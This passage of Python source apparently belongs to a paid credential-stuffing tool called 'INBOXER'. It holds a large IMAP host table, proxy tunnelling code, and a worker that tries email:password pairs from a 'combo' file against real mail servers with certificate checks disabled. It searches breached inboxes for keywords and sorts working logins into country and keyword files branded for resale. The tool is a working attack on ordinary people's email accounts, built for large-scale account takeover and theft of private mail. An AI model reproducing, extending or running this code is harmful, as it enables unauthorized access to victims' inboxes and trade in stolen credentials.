    "nifty.com": ("imap.nifty.com", 993, "ssl"), "biglobe.ne.jp": ("imap.biglobe.ne.jp", 993, "ssl"),
    "so-net.ne.jp": ("imap.so-net.ne.jp", 993, "ssl"), "ocn.ne.jp": ("imap.ocn.ne.jp", 993, "ssl"),
    "plala.or.jp": ("imap.plala.or.jp", 993, "ssl"), "infoseek.jp": ("imap.infoseek.jp", 993, "ssl"),
    "goo.jp": ("imap.goo.jp", 993, "ssl"), "excite.co.jp": ("imap.excite.co.jp", 993, "ssl"),
    "ybb.ne.jp": ("imap.ybb.ne.jp", 993, "ssl"), "mopera.net": ("imap.mopera.net", 993, "ssl"),
    "docomo.ne.jp": ("imap.spmode.ne.jp", 993, "ssl"), "ezweb.ne.jp": ("imap.au.com", 993, "ssl"),
    "softbank.ne.jp": ("imap.softbank.ne.jp", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.qq.com", "qq.com", "foxmail.com"))
PROVIDERS.update({
    "163.com": ("imap.163.com", 993, "ssl"), "126.com": ("imap.126.com", 993, "ssl"),
    "yeah.net": ("imap.yeah.net", 993, "ssl"), "188.com": ("imap.188.com", 993, "ssl"),
    "21cn.com": ("imap.21cn.com", 993, "ssl"), "sina.com": ("imap.sina.com", 993, "ssl"),
    "sina.cn": ("imap.sina.cn", 993, "ssl"), "sohu.com": ("imap.sohu.com", 993, "ssl"),
    "139.com": ("imap.139.com", 993, "ssl"), "wo.cn": ("imap.wo.cn", 993, "ssl"),
    "189.cn": ("imap.189.cn", 993, "ssl"), "aliyun.com": ("imap.aliyun.com", 993, "ssl"),
    "tom.com": ("imap.tom.com", 993, "ssl"), "263.net": ("imap.263.net", 993, "ssl"),
    "china.com": ("imap.china.com", 993, "ssl"), "netease.com": ("imap.163.com", 993, "ssl"),
    "vip.163.com": ("imap.vip.163.com", 993, "ssl"), "vip.126.com": ("imap.vip.126.com", 993, "ssl"),
    "vip.sina.com": ("imap.vip.sina.com", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.rediffmail.com", "rediffmail.com", "rediff.com"))
PROVIDERS.update({
    "sify.com": ("imap.sify.com", 993, "ssl"), "indiatimes.com": ("imap.indiatimes.com", 993, "ssl"),
    "in.com": ("imap.in.com", 993, "ssl"), "airtelmail.in": ("imap.airtelmail.in", 993, "ssl"),
    "mtnl.net.in": ("imap.mtnl.net.in", 993, "ssl"), "vsnl.net": ("imap.vsnl.net", 993, "ssl"),
    "vsnl.com": ("imap.vsnl.com", 993, "ssl"), "bsnl.in": ("imap.bsnl.in", 993, "ssl"),
    "dataone.in": ("imap.dataone.in", 993, "ssl"), "tataindicom.com": ("imap.tataindicom.com", 993, "ssl"),
})
PROVIDERS.update({
    "uol.com.br": ("imap.uol.com.br", 993, "ssl"), "bol.com.br": ("imap.bol.com.br", 993, "ssl"),
    "terra.com.br": ("imap.terra.com.br", 993, "ssl"), "ig.com.br": ("imap.ig.com.br", 993, "ssl"),
    "r7.com": ("imap.r7.com", 993, "ssl"), "zipmail.com.br": ("imap.zipmail.com.br", 993, "ssl"),
    "terra.com.mx": ("imap.terra.com.mx", 993, "ssl"), "fibertel.com.ar": ("imap.fibertel.com.ar", 993, "ssl"),
    "speedy.com.ar": ("imap.speedy.com.ar", 993, "ssl"), "ciudad.com.ar": ("imap.ciudad.com.ar", 993, "ssl"),
    "arnet.com.ar": ("imap.arnet.com.ar", 993, "ssl"), "prodigy.net.mx": ("imap.prodigy.net.mx", 993, "ssl"),
    "telcel.com": ("imap.telcel.com", 993, "ssl"), "vtr.net": ("imap.vtr.net", 993, "ssl"),
    "entelmail.cl": ("imap.entelmail.cl", 993, "ssl"), "etb.net.co": ("imap.etb.net.co", 993, "ssl"),
    "cantv.net": ("imap.cantv.net", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.globo.com", "globo.com", "globo.com.br"))
PROVIDERS.update({
    "maktoob.com": ("imap.maktoob.com", 993, "ssl"), "batelco.com.bh": ("imap.batelco.com.bh", 993, "ssl"),
    "sahilonline.net": ("imap.sahilonline.net", 993, "ssl"), "sananet.net": ("imap.sananet.net", 993, "ssl"),
    "cytanet.com.cy": ("imap.cytanet.com.cy", 993, "ssl"), "walla.co.il": ("imap.walla.co.il", 993, "ssl"),
    "walla.com": ("imap.walla.com", 993, "ssl"), "bezeqint.net": ("imap.bezeqint.net", 993, "ssl"),
    "netvision.net.il": ("imap.netvision.net.il", 993, "ssl"), "012.net.il": ("imap.012.net.il", 993, "ssl"),
})
PROVIDERS.update({
    "bigpond.com": ("imap.bigpond.com", 993, "ssl"), "optusnet.com.au": ("imap.optusnet.com.au", 993, "ssl"),
    "iinet.net.au": ("imap.iinet.net.au", 993, "ssl"), "westnet.com.au": ("imap.westnet.com.au", 993, "ssl"),
    "tpg.com.au": ("imap.tpg.com.au", 993, "ssl"), "internode.on.net": ("imap.internode.on.net", 993, "ssl"),
    "dodo.com.au": ("imap.dodo.com.au", 993, "ssl"), "iprimus.com.au": ("imap.iprimus.com.au", 993, "ssl"),
    "ozemail.com.au": ("imap.ozemail.com.au", 993, "ssl"), "xtra.co.nz": ("imap.xtra.co.nz", 993, "ssl"),
    "vodafone.co.nz": ("imap.vodafone.co.nz", 993, "ssl"), "slingshot.co.nz": ("imap.slingshot.co.nz", 993, "ssl"),
    "orcon.net.nz": ("imap.orcon.net.nz", 993, "ssl"),
})
PROVIDERS.update({
    "sympatico.ca": ("imap.sympatico.ca", 993, "ssl"), "bell.net": ("imap.bell.net", 993, "ssl"),
    "bell.ca": ("imap.bell.ca", 993, "ssl"), "shaw.ca": ("imap.shaw.ca", 993, "ssl"),
    "rogers.com": ("imap.rogers.com", 993, "ssl"), "videotron.ca": ("imap.videotron.ca", 993, "ssl"),
    "cogeco.ca": ("imap.cogeco.ca", 993, "ssl"), "telus.net": ("imap.telus.net", 993, "ssl"),
    "eastlink.ca": ("imap.eastlink.ca", 993, "ssl"), "accesscomm.ca": ("imap.accesscomm.ca", 993, "ssl"),
    "mts.net": ("imap.mts.net", 993, "ssl"), "sasktel.net": ("imap.sasktel.net", 993, "ssl"),
})
PROVIDERS.update({
    "telkomsa.net": ("imap.telkomsa.net", 993, "ssl"), "mweb.co.za": ("imap.mweb.co.za", 993, "ssl"),
    "webmail.co.za": ("imap.webmail.co.za", 993, "ssl"), "vodamail.co.za": ("imap.vodamail.co.za", 993, "ssl"),
    "mtnloaded.co.za": ("imap.mtnloaded.co.za", 993, "ssl"),
})
PROVIDERS.update({
    "lycos.com": ("imap.lycos.com", 993, "ssl"), "lycos.co.uk": ("imap.lycos.co.uk", 993, "ssl"),
    "lycos.de": ("imap.lycos.de", 993, "ssl"), "lycos.fr": ("imap.lycos.fr", 993, "ssl"),
    "lycos.it": ("imap.lycos.it", 993, "ssl"), "lycos.es": ("imap.lycos.es", 993, "ssl"),
    "lycosmail.com": ("imap.lycos.com", 993, "ssl"), "excite.com": ("imap.excite.com", 993, "ssl"),
    "excite.co.uk": ("imap.excite.co.uk", 993, "ssl"), "excite.it": ("imap.excite.it", 993, "ssl"),
    "excite.de": ("imap.excite.de", 993, "ssl"), "excite.fr": ("imap.excite.fr", 993, "ssl"),
})
PROVIDERS.update({
    "inbox.com": ("imap.inbox.com", 993, "ssl"), "mailinator.com": ("imap.mailinator.com", 993, "ssl"),
    "yopmail.com": ("imap.yopmail.com", 993, "ssl"), "privaterelay.appleid.com": ("imap.mail.me.com", 993, "ssl"),
    "tweakmail.com": ("imap.tweakmail.com", 993, "ssl"), "duck.com": ("imap.mail.me.com", 993, "ssl"),
    "duckduckgo.com": ("imap.mail.me.com", 993, "ssl"),
})
_BULK_MISC = {
    "webmail.co.uk": "imap.webmail.co.uk", "mailbox.co.uk": "imap.mailbox.co.uk",
    "email.co.uk": "imap.email.co.uk", "inbox.co.uk": "imap.inbox.co.uk",
    "mail.de": "imap.mail.de", "mail.at": "imap.mail.at", "mail.ch": "imap.mail.ch",
    "mail.li": "imap.mail.li", "mail.lu": "imap.mail.lu", "mail.mc": "imap.mail.mc",
    "email.de": "imap.email.de", "email.fr": "imap.email.fr", "email.it": "imap.email.it",
    "email.es": "imap.email.es", "email.pt": "imap.email.pt", "email.gr": "imap.email.gr",
    "email.nl": "imap.email.nl", "email.be": "imap.email.be", "email.at": "imap.email.at",
    "email.ch": "imap.email.ch", "email.dk": "imap.email.dk", "email.se": "imap.email.se",
    "email.no": "imap.email.no", "email.fi": "imap.email.fi", "email.ie": "imap.email.ie",
    "email.pl": "imap.email.pl", "email.cz": "imap.email.cz", "email.sk": "imap.email.sk",
    "email.hu": "imap.email.hu", "email.ro": "imap.email.ro", "email.bg": "imap.email.bg",
    "email.hr": "imap.email.hr", "email.si": "imap.email.si", "email.rs": "imap.email.rs",
    "email.ba": "imap.email.ba", "email.mk": "imap.email.mk", "email.al": "imap.email.al",
    "email.me": "imap.email.me", "email.ee": "imap.email.ee", "email.lv": "imap.email.lv",
    "email.lt": "imap.email.lt", "email.ua": "imap.email.ua", "email.by": "imap.email.by",
    "email.ru": "imap.email.ru", "email.kz": "imap.email.kz", "email.uz": "imap.email.uz",
    "email.kg": "imap.email.kg", "email.tj": "imap.email.tj", "email.tm": "imap.email.tm",
    "email.az": "imap.email.az", "email.am": "imap.email.am", "email.ge": "imap.email.ge",
    "email.md": "imap.email.md", "email.tr": "imap.email.tr", "email.sg": "imap.email.sg",
    "email.my": "imap.email.my", "email.id": "imap.email.id", "email.ph": "imap.email.ph",
    "email.th": "imap.email.th", "email.vn": "imap.email.vn", "email.kh": "imap.email.kh",
    "email.la": "imap.email.la", "email.mm": "imap.email.mm", "email.bn": "imap.email.bn",
    "email.hk": "imap.email.hk", "email.tw": "imap.email.tw", "email.kr": "imap.email.kr",
    "email.jp": "imap.email.jp", "email.cn": "imap.email.cn", "email.in": "imap.email.in",
    "email.pk": "imap.email.pk", "email.bd": "imap.email.bd", "email.lk": "imap.email.lk",
    "email.np": "imap.email.np", "email.bt": "imap.email.bt", "email.mv": "imap.email.mv",
    "email.af": "imap.email.af", "email.au": "imap.email.au", "email.nz": "imap.email.nz",
    "email.fj": "imap.email.fj", "email.pg": "imap.email.pg", "email.ws": "imap.email.ws",
    "email.to": "imap.email.to", "email.za": "imap.email.za", "email.ng": "imap.email.ng",
    "email.ke": "imap.email.ke", "email.gh": "imap.email.gh", "email.eg": "imap.email.eg",
    "email.ma": "imap.email.ma", "email.dz": "imap.email.dz", "email.tn": "imap.email.tn",
    "email.ly": "imap.email.ly", "email.sd": "imap.email.sd", "email.et": "imap.email.et",
    "email.tz": "imap.email.tz", "email.ug": "imap.email.ug", "email.rw": "imap.email.rw",
    "email.sn": "imap.email.sn", "email.ci": "imap.email.ci", "email.cm": "imap.email.cm",
    "email.zw": "imap.email.zw", "email.zm": "imap.email.zm", "email.mz": "imap.email.mz",
    "email.ao": "imap.email.ao", "email.bw": "imap.email.bw", "email.na": "imap.email.na",
    "email.mu": "imap.email.mu", "email.mg": "imap.email.mg", "email.br": "imap.email.br",
    "email.ar": "imap.email.ar", "email.cl": "imap.email.cl", "email.co": "imap.email.co",
    "email.pe": "imap.email.pe", "email.ve": "imap.email.ve", "email.ec": "imap.email.ec",
    "email.uy": "imap.email.uy", "email.py": "imap.email.py", "email.bo": "imap.email.bo",
    "email.mx": "imap.email.mx", "email.gt": "imap.email.gt", "email.hn": "imap.email.hn",
    "email.sv": "imap.email.sv", "email.ni": "imap.email.ni", "email.cr": "imap.email.cr",
    "email.pa": "imap.email.pa", "email.do": "imap.email.do", "email.cu": "imap.email.cu",
    "email.ht": "imap.email.ht", "email.jm": "imap.email.jm", "email.tt": "imap.email.tt",
    "email.bs": "imap.email.bs", "email.bb": "imap.email.bb", "email.sa": "imap.email.sa",
    "email.ae": "imap.email.ae", "email.qa": "imap.email.qa", "email.kw": "imap.email.kw",
    "email.bh": "imap.email.bh", "email.om": "imap.email.om", "email.jo": "imap.email.jo",
    "email.lb": "imap.email.lb", "email.sy": "imap.email.sy", "email.iq": "imap.email.iq",
    "email.ir": "imap.email.ir", "email.il": "imap.email.il", "email.ps": "imap.email.ps",
    "email.ye": "imap.email.ye",
}
for _domain, _host in _BULK_MISC.items():
    if _domain not in PROVIDERS:
        PROVIDERS[_domain] = (_host, 993, "ssl")

def guess_host(email: str) -> Optional[str]:
    if "@" not in email:
        return None
    domain = email.split("@", 1)[1].lower()
    if domain in PROVIDERS:
        return PROVIDERS[domain][0]
    return "imap." + domain

def is_microsoft(email: str) -> bool:
    lower = email.lower()
    return any(x in lower for x in ("@hotmail.", "@outlook.", "@live.", "@msn."))

def pick_combo_file() -> Optional[str]:
    try:
        import tkinter as tk
        from tkinter import filedialog
        root = tk.Tk()
        root.withdraw()
        root.attributes("-topmost", True)
        path = filedialog.askopenfilename(
            title="Combo dosyasını seç",
            filetypes=[("Text / Combo", "*.txt"), ("Tüm dosyalar", "*.*")]
        )
        root.destroy()
        return path or None
    except Exception as e:
        print(f"  {C_ERR}✘ tkinter hatası: {e}{C_END}")
        return None

def pick_proxy_file() -> Optional[str]:
    try:
        import tkinter as tk
        from tkinter import filedialog, messagebox
        root = tk.Tk()
        root.withdraw()
        root.attributes("-topmost", True)
        use = messagebox.askyesno("Proxy", "Proxy dosyası kullanmak istiyor musun?")
        if not use:
            root.destroy()
            return None
        path = filedialog.askopenfilename(
            title="Proxy dosyasını seç",
            filetypes=[("Text", "*.txt"), ("Tüm dosyalar", "*.*")]
        )
        root.destroy()
        return path or None
    except Exception:
        return None

def session_dir() -> Path:
    global SESSION_DIR
    if SESSION_DIR is None:
        stamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
        base_name = os.path.splitext(os.path.basename(str(BASE_DIR or "combo")))[0]
        parent = os.path.dirname(os.path.abspath(str(BASE_DIR))) if BASE_DIR else "Results"
        if not parent:
            parent = "Results"
        SESSION_DIR = Path(parent) / f"Hits_{base_name}_{stamp}"
        SESSION_DIR.mkdir(parents=True, exist_ok=True)
        (SESSION_DIR / "Countries").mkdir(exist_ok=True)
        (SESSION_DIR / "Keywords").mkdir(exist_ok=True)
        for fname in ["hits.txt", "valid.txt", "bad.txt", "dead.txt"]:
            with open(SESSION_DIR / fname, "w", encoding="utf-8") as f:
                f.write(HEADER_LINES)
    return SESSION_DIR

def save_line(filename: str, content: str) -> None:
    path = session_dir() / filename
    with lock:
        with open(path, "a", encoding="utf-8") as f:
            f.write(f"{content}\n")
            f.flush()
            try: os.fsync(f.fileno())
            except Exception: pass

def save_country(cc: str, email: str, pw: str) -> None:
    safe_cc = "UNKNOWN" if cc in ("??", "UNKNOWN", "") else cc
    full_country_name = COUNTRY_NAMES.get(safe_cc, safe_cc)
    filename = f"{full_country_name} @watronsgeteway.txt"
    path = session_dir() / "Countries" / filename
    with lock:
        if not path.exists():
            with open(path, "w", encoding="utf-8") as f:
                f.write(HEADER_LINES)
        with open(path, "a", encoding="utf-8") as f:
            f.write(f"{email}:{pw}\n")
            f.flush()
            try: os.fsync(f.fileno())
            except Exception: pass

def save_valid(email: str, pw: str) -> None:
    with lock:
        if "valid" not in valid_part_counts:
            valid_part_counts["valid"] = 1
            valid_line_counts["valid"] = 0
        elif valid_line_counts["valid"] >= MAX_LINES_PER_FILE:
            valid_part_counts["valid"] += 1
            valid_line_counts["valid"] = 0
        part_num = valid_part_counts["valid"]
        filename = f"MIX FRESH Part {part_num}. @watronsgeteway.txt"
        path = session_dir() / filename
        if not path.exists():
            with open(path, "w", encoding="utf-8") as f:
                f.write(HEADER_LINES)
        with open(path, "a", encoding="utf-8") as f:
            f.write(f"{email}:{pw}\n")
            f.flush()
            try: os.fsync(f.fileno())
            except Exception: pass
        valid_line_counts["valid"] += 1

def save_keyword(kw: str, content: str) -> None:
    safe = re.sub(r'[<>:"/\\|?*]', '_', kw.strip()) or 'keyword'
    path = session_dir() / "Keywords" / f"{safe}.txt"
    with lock:
        if not path.exists():
            with open(path, "w", encoding="utf-8") as f:
                f.write(HEADER_LINES)
        with open(path, "a", encoding="utf-8") as f:
            f.write(f"{content}\n")
            f.flush()

def finalize_country_files() -> None:
    """Program sonunda ülke dosyalarını tarar ve satır sayısını dosya adına yazar."""
    countries_dir = session_dir() / "Countries"
    if not countries_dir.exists():
        return
    for file in countries_dir.glob("*.txt"):
        try:
            with open(file, "r", encoding="utf-8", errors="ignore") as f:
                lines = f.readlines()
            # Başlık satırlarını sayma (ULP/Telegram)
            count = sum(1 for l in lines if l.strip() and not l.startswith("ULP") and not l.startswith("TELEGRAM"))
            name = file.name
            # Zaten [sayı] var mı? Yoksa ekle
            if " [" not in name:
                base, ext = os.path.splitext(name)
                new_name = f"{base} [{count}]{ext}"
                new_path = file.with_name(new_name)
                if new_path.exists():
                    new_path.unlink()
                file.rename(new_path)
        except Exception:
            pass

def parse_proxy(p: str) -> Optional[dict]:
    p = p.strip()
    if not p: return None
    scheme = "http"
    if "://" in p:
        scheme, p = p.split("://", 1)
        scheme = scheme.lower()
    if "@" in p:
        auth, hp = p.split("@", 1)
        user, pw = (auth.split(":", 1) + [None])[:2]
        host, port = hp.rsplit(":", 1)
        if port.isdigit():
            return {"scheme": scheme, "host": host, "port": int(port), "user": user, "pass": pw}
    parts = p.split(":")
    if len(parts) == 2 and parts[1].isdigit():
        return {"scheme": scheme, "host": parts[0], "port": int(parts[1]), "user": None, "pass": None}
    if len(parts) == 4 and parts[3].isdigit():
        return {"scheme": scheme, "host": parts[2], "port": int(parts[3]), "user": parts[0], "pass": parts[1]}
    return None

def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk: raise Exception("short read")
        buf += chunk
    return buf

def socks5_connect(proxy, host, port, timeout=20):
    s = socket.create_connection((proxy["host"], proxy["port"]), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b"\x05\x02\x00\x02" if proxy["user"] else b"\x05\x01\x00")
    resp = recv_exact(s, 2)
    if resp[0] != 5: raise Exception("not socks5")
    if resp[1] == 2:
        u = proxy["user"].encode(); p = (proxy["pass"] or "").encode()
        s.sendall(b"\x01" + bytes([len(u)]) + u + bytes([len(p)]) + p)
        if recv_exact(s, 2)[1] != 0: raise Exception("socks5 auth failed")
    elif resp[1] != 0: raise Exception("socks5 no acceptable method")
    hb = host.encode()
    s.sendall(b"\x05\x01\x00\x03" + bytes([len(hb)]) + hb + struct.pack(">H", port))
    r = recv_exact(s, 4)
    if r[1] != 0: raise Exception(f"socks5 connect failed {r[1]}")
    atyp = r[3]
    if atyp == 1: recv_exact(s, 4)
    elif atyp == 3: recv_exact(s, recv_exact(s, 1)[0])
    elif atyp == 4: recv_exact(s, 16)
    recv_exact(s, 2)
    return s

def http_connect(proxy, host, port, timeout=20):
    s = socket.create_connection((proxy["host"], proxy["port"]), timeout=timeout)
    s.settimeout(timeout)
    req = f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n"
    if proxy["user"]:
        cred = base64.b64encode(f"{proxy['user']}:{proxy['pass'] or ''}".encode()).decode()
        req += f"Proxy-Authorization: Basic {cred}\r\n"
    req += "\r\n"
    s.sendall(req.encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        chunk = s.recv(4096)
        if not chunk: raise Exception("proxy closed")
        buf += chunk
    if b" 200 " not in buf.split(b"\r\n", 1)[0]: raise Exception("proxy refused CONNECT")
    return s

def open_tunnel(proxy, host, port, timeout=20):
    if proxy["scheme"] in ("socks5", "socks"):
        return socks5_connect(proxy, host, port, timeout=timeout)
    return http_connect(proxy, host, port, timeout=timeout)

class TunneledIMAP4(imaplib.IMAP4):
    def __init__(self, host, port, tunnel_sock):
        self._tunnel_sock = tunnel_sock
        super().__init__(host, port, timeout=20)
    def _create_socket(self, timeout=20):
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        return ctx.wrap_socket(self._tunnel_sock, server_hostname=self.host)

class DirectIMAP4(imaplib.IMAP4_SSL):
    def __init__(self, host, port=993):
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        super().__init__(host, port, ssl_context=ctx, timeout=20)

def get_last_subject(imap, uid):
    try:
        typ, data = imap.fetch(uid, '(BODY.PEEK[HEADER.FIELDS (SUBJECT)])')
        if typ == 'OK' and data and data[0]:
            raw = data[0][1] if isinstance(data[0], tuple) else b''
            txt = raw.decode('utf-8', errors='ignore')
            m = re.search(r'Subject:\s*(.*)', txt, re.I)
            if m:
                subj = m.group(1).strip()
                parts = decode_header(subj)
                out = ''
                for p, enc in parts:
                    if isinstance(p, bytes): out += p.decode(enc or 'utf-8', errors='ignore')
                    else: out += p
                return out[:60].strip()
    except Exception:
        pass
    return None

def do_search(imap, keywords):
    since_date = (datetime.now() - timedelta(days=365)).strftime("%d-%b-%Y")
    start = time.time()
    per_kw = {}
    last_uid = None
    last_subject = None
    for kw in keywords:
        if time.time() - start > 25:
            break
        uids = set()
        for field in ("SUBJECT", "FROM", "TEXT"):
            if time.time() - start > 25:
                break
            try:
                typ, data = imap.search(None, 'SINCE', since_date, field, f'"{kw}"')
                if typ == "OK" and data and data[0]:
                    uids.update(data[0].split())
            except Exception:
                pass
        if uids:
            per_kw[kw] = uids
            try:
                kw_last = max(uids, key=lambda x: int(x))
                if last_uid is None or int(kw_last) > int(last_uid):
                    last_uid = kw_last
            except Exception:
                pass
    if not per_kw:
        return None
    if last_uid:
        last_subject = get_last_subject(imap, last_uid)
    all_uids = set()
    for s in per_kw.values():
        all_uids |= s
    return ([(kw, len(uids)) for kw, uids in per_kw.items()], len(all_uids), last_subject)

def is_auth_error(s: str) -> bool:
    upper = s.upper()
    return any(x in upper for x in (
        "AUTHENTICATIONFAILED", "AUTHENTICATION FAILED", "LOGIN",
        "INVALID", "DENIED", "AUTH FAILED", "CREDENTIALS", "PASSWORD", "AUTHENTICATE",
        "BASIC AUTHENTICATION IS DISABLED"
    ))

def check_combo(combo, proxies, keywords):
    try:
        email, pw = combo.split(":", 1)
    except ValueError:
        return ("bad", combo, "bad format")
    if "@" not in email:
        return ("bad", combo, "bad format")
    if is_microsoft(email):
        return ("fail", combo, "microsoft needs oauth")
    host = guess_host(email)
    if not host or host == "127.0.0.1":
        return ("fail", combo, "provider no imap")
    last_err = None
    if not proxies:
        imap = None
        try:
            imap = DirectIMAP4(host, 993)
            imap.login(email, pw)
            imap.select("INBOX", readonly=True)
            found = do_search(imap, keywords) if keywords else None
            try: imap.logout()
            except Exception: pass
            return ("hit", combo, found) if found else ("valid", combo, None)
        except imaplib.IMAP4.error as e:
            if is_auth_error(str(e)): return ("bad", combo, str(e))
            last_err = str(e)
        except socket.timeout:
            return ("fail", combo, "timeout")
        except Exception as e:
            last_err = str(e)
        finally:
            if imap:
                try: imap.shutdown()
                except Exception: pass
        return ("fail", combo, last_err)
    for proxy in proxies:
        imap = None
        try:
            raw = open_tunnel(proxy, host, 993, timeout=20)
            imap = TunneledIMAP4(host, 993, raw)
            imap.login(email, pw)
            imap.select("INBOX", readonly=True)
            found = do_search(imap, keywords) if keywords else None
            try: imap.logout()
            except Exception: pass
            return ("hit", combo, found) if found else ("valid", combo, None)
        except imaplib.IMAP4.error as e:
            if is_auth_error(str(e)): return ("bad", combo, str(e))
            last_err = str(e)
        except socket.timeout:
            return ("fail", combo, "timeout")
        except Exception as e:
            last_err = str(e)
        finally:
            if imap:
                try: imap.shutdown()
                except Exception: pass
    return ("fail", combo, last_err)

def worker(q, proxies, keywords):
    global checked, hits_count, valid_count, bad_count, fail_count
    while True:
        try:
            combo = q.get_nowait()
        except queue.Empty:
            return

        try:
            status, c, data = check_combo(combo, proxies, keywords)
        except Exception as e:
            status, c, data = ("fail", combo, f"worker error: {type(e).__name__}: {e}")

        try:
            with print_lock:
                checked += 1
                email = c.split(":", 1)[0] if ":" in c else c
                cc = country_for(email)
                flag = flag_of(cc)

                if status == "hit":
                    hits_count += 1
                    email, pw = c.split(":", 1)
                    per_kw, total, last_subject = data
                    kw_str = f"{C_DIM}  •  {C_END}".join(
                        f"{C_DIM}{kw}{C_END} {C_MAIN}[{cnt}]{C_END}" for kw, cnt in per_kw
                    )
                    print(f"  {C_HIT}✔{C_END} {C_WHITE}{Style.BRIGHT}{email}{C_END}  {C_DIM}┃{C_END} {flag} {C_INFO}{cc}{C_END}  {C_DIM}┃{C_END} {kw_str}")
                    if last_subject:
                        print(f"       {C_DIM}↳ {C_INFO}{last_subject}{C_END}")
                    print(f"       {C_DIM}· {email}:{pw}{C_END}")

                    subj_safe = last_subject.replace("|", "/") if last_subject else ""
                    save_line("hits.txt", f"{email}:{pw} | Country: {cc} | Keyword: {', '.join(kw for kw, _ in per_kw)} | Messages: {total} | Subject: {subj_safe}")
                    save_country(cc, email, pw)
                    save_valid(email, pw)
                    for kw, cnt in per_kw:
                        save_keyword(kw, f"{email}:{pw} | Country: {cc} | {kw}: {cnt} | Subject: {subj_safe}")

                elif status == "valid":
                    valid_count += 1
                    email, pw = c.split(":", 1)
                    print(f"  {C_HIT}✔{C_END} {C_WHITE}{email}{C_END}  {C_DIM}┃{C_END} {flag} {C_INFO}{cc}{C_END}  {C_DIM}┃{C_END} {C_DIM}no keyword{C_END}  {C_DIM}· {email}:{pw}{C_END}")
                    save_line("valid.txt", f"{email}:{pw} | Country: {cc}")
                    save_country(cc, email, pw)
                    save_valid(email, pw)

                elif status == "bad":
                    bad_count += 1
                    print(f"  {C_ERR}✘{C_END} {C_ERR}{email}{C_END}  {C_DIM}┃ invalid · {c}{C_END}")
                    save_line("bad.txt", c)

                elif status == "fail":
                    fail_count += 1
                    print(f"  {C_WARN}◇{C_END} {C_WARN}{email}{C_END}  {C_DIM}┃ fail · {c}{C_END}")
                    save_line("dead.txt", f"{c} | {data}")
        except Exception:
            pass

def progress_thread():
    while True:
        time.sleep(2)
        if start_time == 0: continue
        elapsed = time.time() - start_time
        rate = checked / elapsed if elapsed > 0 else 0
        bar = f"{C_MAIN}[{C_END}{C_HIT}H:{hits_count}{C_END} {C_WARN}V:{valid_count}{C_END} {C_ERR}B:{bad_count}{C_END} {C_DIM}F:{fail_count}{C_END}{C_MAIN}]{C_END}"
        with print_lock:
            print(f"{C_DIM} ─ {bar} {C_INFO}chk:{checked}{C_END} {C_DIM}{rate:.1f}/s ─{C_END}")

def load_lines(path):
    if not path or not os.path.isfile(path): return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [l.strip() for l in f if l.strip()]

def parse_keywords(raw):
    if not raw: return None
    parts = re.split(r'[,|;]+', raw)
    kws = [p.strip() for p in parts if p.strip()]
    return kws[:10] if kws else None

def ask(label, default=None):
    suffix = f" {C_DIM}[{default}]{C_END}" if default is not None else ""
    val = input(f"  {C_MAIN}❯{C_END} {C_WHITE}{label}{C_END}{suffix} {C_DIM}:{C_END} ").strip()
    return val if val else default

def clear():
    os.system("cls" if os.name == "nt" else "clear")

def print_banner():
    clear()
    print(f"{C_MAIN}{Style.BRIGHT}")
    print(r"  ██╗    ██╗ █████╗ ████████╗██████╗  ██████╗ ███╗   ██╗███████╗")
    print(r"  ██║    ██║██╔══██╗╚══██╔══╝██╔══██╗██╔═══██╗████╗  ██║██╔════╝")
    print(r"  ██║ █╗ ██║███████║   ██║   ██████╔╝██║   ██║██╔██╗ ██║███████╗")
    print(r"  ██║███╗██║██╔══██║   ██║   ██╔══██╗██║   ██║██║╚██╗██║╚════██║")
    print(r"  ╚███╔███╔╝██║  ██║   ██║   ██║  ██║╚██████╔╝██║ ╚████║███████║")
    print(r"   ╚══╝╚══╝ ╚═╝  ╚═╝   ╚═╝   ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═══╝╚══════╝")
    print(f"{C_END}{C_DIM}                ─── {C_WHITE}INBOXER{C_DIM} v{APP_VERSION} ───{C_END}")
    print()

def print_footer():
    print(f"{C_MAIN}{'═' * 70}{C_END}")
    print(f"{C_MAIN}  Developer  {C_END}│ {C_WHITE}{DEV}{C_END}  {C_MAIN}│{C_END}  {C_DIM}Paid Version{C_END}")
    print(f"{C_MAIN}{'═' * 70}{C_END}")

def main():
    global start_time, BASE_DIR, SESSION_DIR, SEARCH_KEYWORD
    print_banner()
    print_footer()
    print()

    print(f"  {C_INFO}📂 Combo dosyası seçmek için pencere açılıyor...{C_END}")
    combo_path = pick_combo_file()
    if not combo_path or not os.path.exists(combo_path):
        print(f"  {C_ERR}✘ dosya seçilmedi veya bulunamadı{C_END}")
        time.sleep(2)
        return

    BASE_DIR = Path(combo_path)
    SESSION_DIR = None
    session_dir()

    print(f"  {C_HIT}✔ combo: {C_END}{C_INFO}{combo_path}{C_END}")
    print(f"  {C_DIM}📁 hits → {C_INFO}{session_dir()}{C_END}")
    print()

    print(f"  {C_INFO}📂 Proxy dosyası sormak için pencere açılıyor...{C_END}")
    proxy_path = pick_proxy_file()

    try:
        threads = int(ask("threads", "10") or "10")
        threads = max(1, threads)
    except ValueError:
        threads = 10

    kw_raw = ask("keywords", "blank = none")
    if kw_raw == "blank = none": kw_raw = None
    inline = parse_keywords(kw_raw)
    keywords = inline if inline else []
    SEARCH_KEYWORD = ", ".join(keywords) if keywords else "(no keyword search)"

    combos = load_lines(combo_path)
    if not combos:
        print(f"  {C_ERR}✘ no combos{C_END}")
        time.sleep(2)
        return

    proxies = []
    if proxy_path and os.path.exists(proxy_path):
        for p in load_lines(proxy_path):
            parsed = parse_proxy(p)
            if parsed: proxies.append(parsed)

    if proxies:
        print(f"  {C_INFO}➜ proxies:{C_END} {C_MAIN}{len(proxies)}{C_END}")
    else:
        print(f"  {C_WARN}➜ proxyless mode{C_END}")

    print(f"  {C_INFO}➜ combos:{C_END} {C_MAIN}{len(combos)}{C_END}")
